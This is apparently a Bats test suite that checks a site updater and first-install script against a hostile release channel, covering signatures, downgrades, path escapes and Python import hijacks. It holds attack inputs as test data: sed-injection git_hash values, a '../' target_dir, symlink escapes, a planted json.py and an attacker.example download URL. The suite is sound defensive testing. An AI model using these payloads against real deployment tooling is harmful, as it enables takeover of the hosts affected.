#!/usr/bin/env bats
# What a release channel can and cannot make a host do. The attacker writes the
# channel JSON and any object in the bucket, and holds no signing key. The real
# lib/update-site.sh and deploy-site.sh run with real keys, signatures and
# encryption; only docker, curl and system administration commands are stubs.
# Payloads are from the 2026-12 security audit.
#
# Signatures are ECDSA P-384 and RSA, which every supported OpenSSL can make.
# ML-DSA-87 is covered in tests/lib/test_decrypt_signatures.bats. Encryption is
# format v1 (AES-256-CBC), because v2 needs Python's cryptography package.

load 'helpers/common'

OLD_TREE=1111111111111111111111111111111111111111
TREE=2222222222222222222222222222222222222222
API_TREE=3333333333333333333333333333333333333333
BUILT=2026-12-20T10:00:00Z

setup_file() {
    cd "$BATS_FILE_TMPDIR"
    openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-384 -out ec.key 2> /dev/null
    openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:3072 -out rsa.key 2> /dev/null
    openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-384 -out attacker.key 2> /dev/null
    openssl pkey -in ec.key -pubout -out ec.pub
    openssl pkey -in rsa.key -pubout -out rsa.pub
    printf 'test artifact key' > aes.raw
    base64 < aes.raw > aes.txt
}

setup() {
    setup_mocks
    KEYS="$BATS_FILE_TMPDIR"
    WORK="$(cd "$BATS_TEST_TMPDIR" && pwd -P)"
    PROJ="$WORK/site"
    export SERVE="$WORK/serve" CALLS="$WORK/calls.log"
    export DH_ARTIFACT_POLICY_DIR="$WORK/policy.d" DH_ARTIFACT_STATE_DIR="$WORK/state"
    mkdir -p "$PROJ/secrets" "$SERVE" "$DH_ARTIFACT_POLICY_DIR"
    : > "$CALLS"
    local key="${PROJ#/}"
    POLICY="$DH_ARTIFACT_POLICY_DIR/${key//\//-}.conf"
    STATE="$DH_ARTIFACT_STATE_DIR/${key//\//-}"
    UPDATE_SITE="$REPO_ROOT/lib/update-site.sh"

    echo '{}' > "$PROJ/secrets/gcs_service_account.json"
    cat "$KEYS/rsa.pub" "$KEYS/ec.pub" > "$PROJ/secrets/artifact_signing_public_key.pem"
    cp "$KEYS/aes.txt" "$PROJ/secrets/artifact_aes_key.txt"
    # As the previous version of the updater left it.
    cat > "$PROJ/.env" <<ENV
COMPOSE_PROJECT_NAME=site
GCS_BUCKET=gs://bucket
RELEASE_CHANNEL=main-latest
INFRA_HASH=$OLD_TREE
INFRA_SIGNED=true
INFRA_ENCRYPTED=true
INFRA_ARTIFACT=./artifact-cache/infra-old.tar.gz
API_GIT_HASH=$API_TREE
API_SIGNED=true
API_ENCRYPTED=true
API_TARGET_DIR=
KEEP_ME=keep
ARTIFACT_NAMES=api
ENV
    chmod 600 "$PROJ/.env"
    cp -p "$PROJ/.env" "$WORK/env.before"

    seed_gcs_token "$PROJ/secrets/gcs_service_account.json"
    create_mock_with_body docker '
echo "docker $*" >> "$CALLS"
case "$*" in
    *"config --format json"*) echo "{\"services\": {}}" ;;
    *"--services"*) echo api ;;
esac
exit 0'
    # Serves $SERVE/<last part of the URL>.
    create_mock_with_body curl '
auth=no out=""
for arg in "$@"; do [[ "$arg" != "Authorization: Bearer test-token" ]] || auth=yes; url="$arg"; done
while [[ $# -gt 0 ]]; do [[ "$1" != -o ]] || out="$2"; shift; done
echo "curl $url auth=$auth" >> "$CALLS"
cat "$SERVE/${url##*/}" > "${out:-/dev/stdout}"'
}

teardown() { rm -f "${TOKEN_CACHE:-}" "${SITE_TOKEN_CACHE:-}"; }

# _payload LABEL — a plain archive with a compose file, a pre-start hook that
# records LABEL in $CALLS when it runs, and a marker file. Prints its path.
_payload() {
    local d="$WORK/payload-$1"
    mkdir -p "$d/infra/hooks"
    echo "services: {}" > "$d/docker-compose.yml"
    echo "$1" > "$d/MARKER"
    echo '{"hooks":[{"script":"infra/hooks/pre.sh","trigger":"update","phase":"pre-start"}]}' > "$d/infra/lifecycle-hooks.json"
    echo "echo 'hook of $1 ran' >> '$CALLS'" > "$d/infra/hooks/pre.sh"
    tar -czf "$d.tar.gz" -C "$d" .
    echo "$d.tar.gz"
}

# _bundle FILE TYPE GIT_HASH CREATED_AT [SIGNING_KEY] — a signed and encrypted
# bundle at $SERVE/FILE, to the contract of the publisher's encrypt.sh.
_bundle() {
    local d="$WORK/bundle-$1" payload
    payload="$(_payload "${1%.tar.gz}")"
    mkdir -p "$d"
    openssl enc -aes-256-cbc -pbkdf2 -iter 100000 -pass "file:$KEYS/aes.raw" -in "$payload" -out "$d/payload.enc"
    printf '{"type":"%s","git_hash":"%s","git_branch":"main","created_at":"%s","payload_checksum":"%s","payload_sha384":"%s","encryption":{"format_version":1}}' \
        "$2" "$3" "$4" "$(openssl dgst -sha256 -r "$d/payload.enc" | awk '{print $1}')" \
        "$(openssl dgst -sha384 -r "$d/payload.enc" | awk '{print $1}')" > "$d/manifest.json"
    openssl dgst -sha256 -sign "$KEYS/rsa.key" -out "$d/signature.sig" "$d/payload.enc"
    openssl dgst -sha384 -sign "${5:-$KEYS/ec.key}" -out "$d/signature.ecdsa-p384.sig" "$d/manifest.json"
    tar -czf "$SERVE/$1" -C "$d" .
}

# _entry GIT_HASH FILE [EXTRA] — a channel entry; a field in EXTRA replaces the default.
_entry() {
    printf '{"git_hash":"%s","signed":true,"encrypted":true,"type":"gcs","bucket":"bucket","path":"releases/%s"%s}' \
        "$1" "$2" "${3:+,$3}"
}

# _channel INFRA_ENTRY [ARTIFACT_ENTRY...]
_channel() {
    local infra="$1" IFS=,
    shift
    printf '{"infra":%s,"artifacts":[%s]}' "$infra" "$*" > "$SERVE/main-latest.json"
}

_api() { _entry "${1:-$API_TREE}" "${2:-api-$API_TREE.tar.gz}" "\"name\":\"api\"${3:+,$3}"; }

_update() { run bash "$UPDATE_SITE" "$PROJ" "$@"; }

# Nothing was installed: no hook, no volume write, no extracted file, .env as it was.
_nothing_installed() {
    [ "$status" -ne 0 ] || { echo "the update succeeded"; return 1; }
    cmp "$PROJ/.env" "$WORK/env.before" || return 1
    [ ! -e "$PROJ/MARKER" ] || return 1
    [ ! -e "$PROJ/artifact-cache/infra.tar.gz" ] || return 1
    refute_file_contains "$CALLS" "hook of"
    refute_file_contains "$CALLS" "docker run"
    refute_file_contains "$CALLS" " up "
}

_installed() {
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(cat "$PROJ/MARKER")" = "$1" ] || return 1
    assert_file_contains "$CALLS" "hook of $1 ran"
}

# ── a normal release ──────────────────────────────────────────────────────────

@test "update: a normal release installs over the previous version's .env with no operator action" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _bundle "api-$TREE.tar.gz" api "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api "$TREE" "api-$TREE.tar.gz")"
    _update
    _installed "infra-$TREE"
    grep -qx "INFRA_HASH=$TREE" "$PROJ/.env"
    grep -qx "API_GIT_HASH=$TREE" "$PROJ/.env"
    grep -qx "INFRA_ARTIFACT=./artifact-cache/infra-$TREE.tar.gz" "$PROJ/.env"
    grep -qx "KEEP_ME=keep" "$PROJ/.env"
    [ "$(file_mode "$PROJ/.env")" = 600 ]
    assert_file_contains "$CALLS" "docker run --rm -v site_api_artifact:/dst"
    [ "$(cat "$STATE/infra.created_at")" = "$BUILT" ]
    [ "$(cat "$STATE/api.created_at")" = "$BUILT" ]
    [[ "$output" != *"INSTALLED WITHOUT"* ]] || return 1
    # The next timer run finds nothing to do.
    _update
    [ "$status" -eq 0 ]
    [[ "$output" == *"nothing to do"* ]]
}

@test "update: the bucket token goes to Google storage only, not to a host the channel names" {
    printf 'allow-unsigned theme\nallow-unencrypted theme\n' > "$POLICY"
    cp "$(_payload theme)" "$SERVE/theme.tar.gz"
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" "$(_api)" \
        '{"name":"theme","git_hash":"t1","signed":false,"encrypted":false,"type":"https","url":"https://attacker.example/theme.tar.gz","target_dir":"themes/custom"}'
    _update
    [ "$status" -eq 0 ]
    assert_file_contains "$CALLS" "curl https://storage.googleapis.com/bucket/channels/main-latest.json auth=yes"
    assert_file_contains "$CALLS" "curl https://attacker.example/theme.tar.gz auth=no"
    [ "$(cat "$PROJ/themes/custom/MARKER")" = theme ]
    grep -qx "THEME_TARGET_DIR=themes/custom" "$PROJ/.env"
}

# ── AC1: the host decides what must be signed and encrypted ───────────────────

@test "AC1 update: signed false with a signing key on the host installs nothing" {
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false')" "$(_api)"
    _update
    _nothing_installed
    [[ "$output" == *"allow-unsigned infra"* && "$output" == *"$POLICY"* ]] || return 1
    refute_file_contains "$CALLS" "evil.tar.gz"
}

@test "AC1 update: signed \"yes\" installs nothing" {
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    _channel "$(_entry evil evil.tar.gz '"signed":"yes","encrypted":false')" "$(_api)"
    _update
    _nothing_installed
}

@test "AC1 update: an encrypted bundle signed with a key the host does not hold installs nothing" {
    _bundle evil.tar.gz infra evil "$BUILT" "$KEYS/attacker.key"
    _channel "$(_entry evil evil.tar.gz '"signed":false')" "$(_api)"
    _update
    _nothing_installed
    _channel "$(_entry evil evil.tar.gz)" "$(_api)"
    _update
    _nothing_installed
    [[ "$output" == *"signature verification FAILED"* ]]
}

@test "AC1 update: type local installs nothing" {
    _payload evil > /dev/null
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" \
        "$(_api evil evil.tar.gz "\"type\":\"local\",\"directory\":\"$WORK/payload-evil\"")"
    _update
    _nothing_installed
    [ ! -L "$PROJ/artifact-cache/api" ]
    [[ "$output" == *"allow-local api"* ]]
}

@test "AC1 update: --dry-run and --force refuse an unsigned artifact too" {
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false')" "$(_api)"
    _update --dry-run
    _nothing_installed
    _update --force
    _nothing_installed
}

@test "AC1 update: the channel, the site's .env and a file in the site directory cannot grant an exception" {
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    mkdir -p "$PROJ/policy.d"
    echo 'allow-unsigned infra' > "$PROJ/policy.d/$(basename "$POLICY")"
    echo "DH_ARTIFACT_POLICY_DIR=$PROJ/policy.d" >> "$PROJ/.env"
    cp "$PROJ/.env" "$WORK/env.before"
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false,"allow-unsigned":true,"allow_downgrade":true')" "$(_api)"
    _update
    _nothing_installed
}

@test "AC1 update: a file already in artifact-cache under the channel's name is not trusted" {
    mkdir -p "$PROJ/artifact-cache"
    cp "$(_payload evil)" "$PROJ/artifact-cache/infra-$TREE.tar.gz"
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api)"
    _update
    _installed "infra-$TREE"
    refute_file_contains "$CALLS" "hook of evil"
}

@test "AC1 update: one refused artifact leaves the whole release uninstalled" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _bundle "api-$TREE.tar.gz" api "$TREE" "$BUILT" "$KEYS/attacker.key"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api "$TREE" "api-$TREE.tar.gz")"
    _update
    _nothing_installed
    [ ! -e "$STATE/infra.created_at" ]
}

@test "AC1 update: the host policy file allows exactly the artifact it names" {
    printf 'allow-unsigned infra\nallow-unencrypted infra\n' > "$POLICY"
    cp "$(_payload plain)" "$SERVE/plain.tar.gz"
    _channel "$(_entry plain plain.tar.gz '"signed":false,"encrypted":false')" "$(_api)"
    _update
    _installed plain
    grep -qx INFRA_SIGNED=false "$PROJ/.env"
    _channel "$(_entry plain plain.tar.gz '"signed":false,"encrypted":false')" \
        "$(_api other plain-api.tar.gz '"signed":false,"encrypted":false')"
    _update
    [ "$status" -ne 0 ]
    grep -qx "API_GIT_HASH=$API_TREE" "$PROJ/.env"
}

@test "AC1: a policy file that others can write stops the update and the first install" {
    printf 'allow-unsigned infra\nallow-unencrypted infra\n' > "$POLICY"
    chmod 666 "$POLICY"
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false')" "$(_api)"
    _update
    _nothing_installed
    [[ "$output" == *"policy file $POLICY refused"* ]] || return 1
    _deploy
    _not_deployed
    [[ "$output" == *"policy file $POLICY refused"* ]]
}

@test "AC1 update: a local artifact named in the policy file is linked, and not written to a volume" {
    echo 'allow-local api' > "$POLICY"
    _payload api > /dev/null
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" \
        "$(_api external x.tar.gz "\"type\":\"local\",\"directory\":\"$WORK/payload-api\"")"
    _update
    [ "$status" -eq 0 ]
    [ "$(cat "$PROJ/artifact-cache/api/MARKER")" = api ]
    refute_file_contains "$CALLS" "docker run"
    # A forced restart from the cache needs the same permission.
    cp "$(_payload infra)" "$PROJ/artifact-cache/infra-old.tar.gz"
    _update --skip-artifact-download --force
    [ "$status" -eq 0 ]
    refute_file_contains "$CALLS" "docker run"
    rm "$POLICY"
    _update --skip-artifact-download --force
    [ "$status" -ne 0 ]
    [[ "$output" == *"allow-local api"* ]]
}

@test "AC1 update: a local infra directory named in the policy file is copied" {
    echo 'allow-local infra' > "$POLICY"
    _payload local-infra > /dev/null
    _channel "$(_entry external x.tar.gz "\"type\":\"local\",\"directory\":\"$WORK/payload-local-infra\"")" "$(_api)"
    _update
    _installed local-infra
}

@test "AC1 update: --skip-artifact-download does not install a cached archive recorded as unsigned" {
    mkdir -p "$PROJ/artifact-cache"
    cp "$(_payload evil)" "$PROJ/artifact-cache/infra-old.tar.gz"
    sed 's/INFRA_SIGNED=true/INFRA_SIGNED=false/' "$PROJ/.env" > "$WORK/env" && cat "$WORK/env" > "$PROJ/.env"
    cp "$PROJ/.env" "$WORK/env.before"
    _update --skip-artifact-download --force
    _nothing_installed
    [[ "$output" == *"allow-unsigned infra"* ]]
}

@test "AC1 update: a host without keys keeps installing unsigned artifacts, with a loud warning" {
    rm "$PROJ"/secrets/artifact_*
    cp "$(_payload plain)" "$SERVE/plain.tar.gz"
    _channel "$(_entry plain plain.tar.gz '"signed":false,"encrypted":false')" "$(_api)"
    _update
    _installed plain
    [[ "$output" == *"INSTALLED WITHOUT A SIGNATURE CHECK"* ]]
}

# ── AC2: an archive stays inside the site directory ───────────────────────────

_theme() { _entry t1 theme.tar.gz "\"name\":\"theme\",\"target_dir\":\"$1\""; }

@test "AC2 update: target_dir with .. is refused before anything is created, even for a signed bundle" {
    _bundle theme.tar.gz theme t1 "$BUILT"
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api)" "$(_theme ../ESCAPE-TEST)"
    _update
    _nothing_installed
    [ ! -e "$WORK/ESCAPE-TEST" ]
    [[ "$output" == *"target_dir '../ESCAPE-TEST' refused"* ]]
}

@test "AC2 update: a symlink that leaves the site directory is refused before anything is extracted" {
    _bundle theme.tar.gz theme t1 "$BUILT"
    mkdir "$WORK/outside"
    ln -s "$WORK/outside" "$PROJ/themes"
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" "$(_api)" "$(_theme themes/x)"
    _update
    _nothing_installed
    [ -z "$(ls "$WORK/outside")" ]
}

@test "AC2 update: an archive that would write through a symlink in its target is refused" {
    _bundle theme.tar.gz theme t1 "$BUILT"
    mkdir "$WORK/outside" "$PROJ/theme"
    ln -s "$WORK/outside" "$PROJ/theme/infra"
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" "$(_api)" "$(_theme theme)"
    _update
    _nothing_installed
    [ -z "$(ls "$WORK/outside")" ]
}

@test "AC2 update: target_dir cannot replace the keys on the host" {
    _bundle theme.tar.gz theme t1 "$BUILT"
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" "$(_api)" "$(_theme secrets)"
    _update
    _nothing_installed
    [ ! -e "$PROJ/secrets/MARKER" ]
}

# ── AC3: channel values are data ──────────────────────────────────────────────

@test "AC3 update: a git_hash with a sed program is refused, even with a validly signed bundle" {
    _bundle theme.tar.gz theme t1 "$BUILT"
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE|\\n1{h\\ns/.*/CHANNEL-CHOSEN CONTENT/w $WORK/planted\\ng\\n}\\n#" "infra-$TREE.tar.gz")" "$(_api)"
    _update
    _nothing_installed
    [ ! -e "$WORK/planted" ]
    _channel "$(_entry "$OLD_TREE" infra-old.tar.gz)" \
        "$(_api 'h1|;s/^KEEP_ME=.*/KEEP_ME=REWRITTEN/;#')"
    _update
    _nothing_installed
    [[ "$output" == *"invalid git_hash"* ]]
}

# ── AC4: a signature is good for one artifact, and not for an older one ───────

@test "AC4 update: a bundle signed for another artifact is refused" {
    _bundle evil.tar.gz api "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" evil.tar.gz)" "$(_api)"
    _update
    _nothing_installed
    [[ "$output" == *"the signed manifest says type='api', but 'infra' is being installed"* ]] || return 1
    _update --allow-downgrade
    _nothing_installed
}

@test "AC4 update: a bundle signed for another git_hash is refused" {
    _bundle evil.tar.gz infra "$TREE" "$BUILT"
    _channel "$(_entry vnext evil.tar.gz)" "$(_api)"
    _update
    _nothing_installed
    [[ "$output" == *"git_hash="* ]] || return 1
    _update --allow-downgrade
    _nothing_installed
}

# Install infra built at $BUILT, then offer one built a week earlier.
_offer_older() {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api)"
    _update
    _installed "infra-$TREE"
    cp "$PROJ/.env" "$WORK/env.before"
    _bundle older.tar.gz infra "$OLD_TREE" 2026-12-13T10:00:00Z
    _channel "$(_entry "$OLD_TREE" older.tar.gz)" "$(_api)"
}

@test "AC4 update: a bundle built before the installed one is refused" {
    _offer_older
    _update
    [ "$status" -ne 0 ]
    cmp "$PROJ/.env" "$WORK/env.before"
    [ "$(cat "$PROJ/MARKER")" = "infra-$TREE" ]
    [ "$(cat "$STATE/infra.created_at")" = "$BUILT" ]
    [[ "$output" == *"downgrade refused"*"--allow-downgrade"*"allow-downgrade infra"* ]]
}

@test "AC4 update: --allow-downgrade accepts the older bundle and records it" {
    _offer_older
    _update --allow-downgrade
    _installed older
    [ "$(cat "$STATE/infra.created_at")" = 2026-12-13T10:00:00Z ]
}

@test "AC4 update: an allow-downgrade line in the policy file accepts the older bundle" {
    _offer_older
    echo 'allow-downgrade infra' > "$POLICY"
    _update
    _installed older
}

@test "AC4 update: with only an RSA key the older bundle still installs, with a warning" {
    # RSA signs the payload and not the manifest, so there is nothing to compare.
    cp "$KEYS/rsa.pub" "$PROJ/secrets/artifact_signing_public_key.pem"
    _offer_older
    _update
    _installed older
    [[ "$output" == *"type, git_hash and age are NOT checked"* ]] || return 1
    [ ! -e "$STATE/infra.created_at" ]
}

# ── AC6: Python modules in the site directory are not imported ────────────────

_plant_json_py() { printf 'open("%s", "a").write("x")\nraise SystemExit(1)\n' "$WORK/imported" > "$1/json.py"; }

@test "AC6 update: a json.py planted in the site directory is not imported" {
    python3 -c 'import sys; sys.exit(sys.version_info < (3, 11))' || skip "PYTHONSAFEPATH needs Python 3.11"
    _plant_json_py "$PROJ"
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api)"
    cd "$PROJ" # as WorkingDirectory= in the systemd unit
    _update
    [ ! -e "$WORK/imported" ]
    _installed "infra-$TREE"
    _update --skip-artifact-download --always-run-hooks
    [ "$status" -eq 0 ]
    [ ! -e "$WORK/imported" ]
}

@test "AC6 decrypt: a json.py in the working directory is not imported" {
    python3 -c 'import sys; sys.exit(sys.version_info < (3, 11))' || skip "PYTHONSAFEPATH needs Python 3.11"
    _plant_json_py "$PROJ"
    _bundle infra.tar.gz infra "$TREE" "$BUILT"
    cd "$PROJ"
    ARTIFACT_SIGNING_PUBLIC_KEY="$(cat "$KEYS/ec.pub")" SKIP_SIGNATURE=false \
        run bash "$REPO_ROOT/lib/decrypt.sh" --bundle "$SERVE/infra.tar.gz" --dry-run
    [ ! -e "$WORK/imported" ]
    [ "$status" -eq 0 ]
}

# ── first install: deploy-site.sh ─────────────────────────────────────────────

# _deploy [option...] — run deploy-site.sh for a new site in $PROJ. Its copy of the
# repository has no scripts/, which would change the host's network and firewall.
_deploy() {
    if [[ ! -d "$WORK/repo" ]]; then
        mkdir "$WORK/repo" "$WORK/given"
        ln -s "$REPO_ROOT/lib" "$WORK/repo/lib"
        cp "$REPO_ROOT/deploy-site.sh" "$WORK/repo/"
        mv "$PROJ"/secrets/* "$WORK/given/"
        rm -rf "$PROJ"
        SITE_TOKEN_CACHE="$TOKEN_CACHE" # update-site.sh reads the key at its place in the site
        seed_gcs_token "$WORK/given/gcs_service_account.json"
        local name
        for name in id chown useradd systemctl ss; do create_mock "$name"; done
    fi
    # The test user is not root and cannot write /var/log.
    run bash -c '
        source "$1/deploy-site.sh"
        shift
        check_root() { :; }
        mkdir() { [[ "$*" == *"/var/log/"* ]] || command mkdir "$@"; }
        main "$@"' _ "$WORK/repo" --site-name site --deploy-dir "$PROJ" --kong-port 8443 --apisix-port 9443 \
        --gcs-bucket gs://bucket --gcs-key-file "$WORK/given/gcs_service_account.json" \
        --artifact-aes-key-file "$WORK/given/artifact_aes_key.txt" \
        --artifact-signing-pub-key-file "$WORK/given/artifact_signing_public_key.pem" \
        --setup-timer no --setup-logrotate no --env-set EXTRA=1 "$@"
}

_not_deployed() {
    [ "$status" -ne 0 ] || { echo "the deployment succeeded"; return 1; }
    [ ! -e "$PROJ/MARKER" ] || return 1
    [ ! -e "$PROJ/.env" ] || return 1
    refute_file_contains "$CALLS" "docker run"
}

@test "first install: a normal release installs and records its age" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _bundle "api-$TREE.tar.gz" api "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api "$TREE" "api-$TREE.tar.gz")"
    _deploy
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(cat "$PROJ/MARKER")" = "infra-$TREE" ]
    grep -qx "INFRA_HASH=$TREE" "$PROJ/.env"
    grep -qx "API_GIT_HASH=$TREE" "$PROJ/.env"
    grep -qx "EXTRA=1" "$PROJ/.env"
    [ "$(cat "$STATE/infra.created_at")" = "$BUILT" ]
    [ "$(cat "$STATE/api.created_at")" = "$BUILT" ]
    [ "$(find "$PROJ/artifact-cache" -name '.*.download*')" = "" ]
}

@test "AC1 first install: unsigned or local infra installs nothing when a signing key is given" {
    cp "$(_payload evil)" "$SERVE/evil.tar.gz"
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false')"
    _deploy
    _not_deployed
    [[ "$output" == *"allow-unsigned infra"* ]] || return 1
    _channel "$(_entry evil evil.tar.gz "\"type\":\"local\",\"directory\":\"$WORK/payload-evil\"")"
    _deploy
    _not_deployed
    [[ "$output" == *"allow-local infra"* ]]
}

@test "AC1 first install: an unsigned artifact stops the installation before infra is extracted" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api evil evil.tar.gz '"signed":false,"encrypted":false')"
    _deploy
    _not_deployed
    [[ "$output" == *"allow-unsigned api"* ]]
}

@test "AC1 first install: the host policy file allows the infra it names" {
    printf 'allow-local infra\n' > "$POLICY"
    _payload local-infra > /dev/null
    _channel "$(_entry external x.tar.gz "\"type\":\"local\",\"directory\":\"$WORK/payload-local-infra\"")"
    _deploy
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(cat "$PROJ/MARKER")" = local-infra ]
}

@test "AC1 first install: a key file that does not exist stops the installation" {
    _channel "$(_entry evil evil.tar.gz '"signed":false,"encrypted":false')"
    _deploy --artifact-signing-pub-key-file "$WORK/no-such-key.pem"
    _not_deployed
    [[ "$output" == *"Artifact key file not found"* ]]
}

@test "AC3 first install: a git_hash with a sed program is refused" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE|;s/^DEPLOY_MODE=.*/DEPLOY_MODE=REWRITTEN/;#" "infra-$TREE.tar.gz")"
    _deploy
    _not_deployed
}

@test "AC4 first install: infra signed for another artifact or git_hash is refused" {
    _bundle evil.tar.gz api "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" evil.tar.gz)"
    _deploy
    _not_deployed
    _bundle evil2.tar.gz infra "$TREE" "$BUILT"
    _channel "$(_entry vnext evil2.tar.gz)"
    _deploy
    _not_deployed
}

@test "AC4 redeploy: older infra is refused, and accepted with --allow-downgrade" {
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _bundle "api-$TREE.tar.gz" api "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")" "$(_api "$TREE" "api-$TREE.tar.gz")"
    _deploy
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    _bundle older.tar.gz infra "$OLD_TREE" 2026-12-13T10:00:00Z
    _channel "$(_entry "$OLD_TREE" older.tar.gz)" "$(_api "$TREE" "api-$TREE.tar.gz")"
    _deploy
    [ "$status" -ne 0 ]
    [ "$(cat "$PROJ/MARKER")" = "infra-$TREE" ]
    grep -qx "INFRA_HASH=$TREE" "$PROJ/.env"
    _deploy --allow-downgrade --force
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [ "$(cat "$PROJ/MARKER")" = older ]
    grep -qx "INFRA_HASH=$OLD_TREE" "$PROJ/.env"
}

@test "AC6 first install: a json.py in the working directory is not imported" {
    python3 -c 'import sys; sys.exit(sys.version_info < (3, 11))' || skip "PYTHONSAFEPATH needs Python 3.11"
    _bundle "infra-$TREE.tar.gz" infra "$TREE" "$BUILT"
    _channel "$(_entry "$TREE" "infra-$TREE.tar.gz")"
    mkdir "$WORK/cwd"
    _plant_json_py "$WORK/cwd"
    cd "$WORK/cwd"
    _deploy
    [ ! -e "$WORK/imported" ]
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
}
